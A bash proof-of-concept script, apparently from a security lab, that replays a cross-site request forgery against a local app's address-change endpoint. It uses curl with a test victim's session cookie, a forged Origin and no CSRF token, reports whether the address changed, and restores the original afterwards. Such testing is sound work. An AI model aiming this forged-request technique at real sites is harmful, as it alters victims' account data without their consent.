#!/usr/bin/env bash
# PoC #5/#4 — CSRF on POST /settings/address (no anti-CSRF token)
# Succeeds on the vulnerable edition, fails on the secure edition.
# MUTATING: changes the victim's address, then AUTO-RESTORES it.
#
# The browser reproduction is csrf_attacker.html, served from the separate
# PoC origin (http://127.0.0.1:8081/profiles/csrf_attacker.html). This script
# replays the SAME forged request with curl: a state-changing POST carrying the
# victim's session cookie and an attacker Origin, but NO csrf_token field.
set -u
BASE_URL="${BASE_URL:-http://127.0.0.1:5000}"
POC_ORIGIN="${POC_ORIGIN:-http://127.0.0.1:8081}"
VICTIM="${CSRF_VICTIM:-giorgos}"
PASS="${CSRF_PASS:-Student123!}"
JAR="$(mktemp)"
FORGED="FORGED_BY_CSRF"

echo "== PoC #5 Cross-Site Request Forgery =="
echo "Target: $BASE_URL/settings/address   (attacker origin: $POC_ORIGIN)"

echo "[1] Victim '$VICTIM' logs in to the app (normal session) ..."
curl -s -c "$JAR" -b "$JAR" "$BASE_URL/login" --data "username=$VICTIM&password=$PASS" -o /dev/null

# Save current address for restore.
settings="$(curl -s -b "$JAR" "$BASE_URL/settings")"
ORIG_LINE1="$(printf '%s' "$settings" | sed -n 's/.*name="line1"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
ORIG_CITY="$(printf '%s' "$settings" | sed -n 's/.*name="city"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
ORIG_PC="$(printf '%s' "$settings" | sed -n 's/.*name="postal_code"[^>]*value="\([^"]*\)".*/\1/p' | head -1)"
: "${ORIG_LINE1:=25 Example Street}" "${ORIG_CITY:=Paphos}" "${ORIG_PC:=8010}"

restore() {
  echo "[*] Restoring '$VICTIM' address to: $ORIG_LINE1, $ORIG_CITY, $ORIG_PC"
  curl -s -b "$JAR" "$BASE_URL/settings/address" \
    --data-urlencode "line1=$ORIG_LINE1" \
    --data-urlencode "city=$ORIG_CITY" \
    --data-urlencode "postal_code=$ORIG_PC" -o /dev/null
  rm -f "$JAR"
}
trap restore EXIT

echo "[2] Forged cross-site POST (victim cookie, attacker Origin, NO token) ..."
code="$(curl -s -o /dev/null -w '%{http_code}' -b "$JAR" \
  -H "Origin: $POC_ORIGIN" -H "Referer: $POC_ORIGIN/profiles/csrf_attacker.html" \
  "$BASE_URL/settings/address" \
  --data "line1=$FORGED&city=Attacker City&postal_code=9999")"
echo "    forged POST returned HTTP $code"

echo "[3] Reading the victim's address back ..."
after="$(curl -s -b "$JAR" "$BASE_URL/settings")"
if echo "$after" | grep -q "$FORGED"; then
  echo "RESULT: VULNERABLE — the forged request changed the address to '$FORGED'."
  exit 0
else
  echo "RESULT: NOT VULNERABLE — the forged request was rejected; address unchanged (secure)."
  exit 1
fi
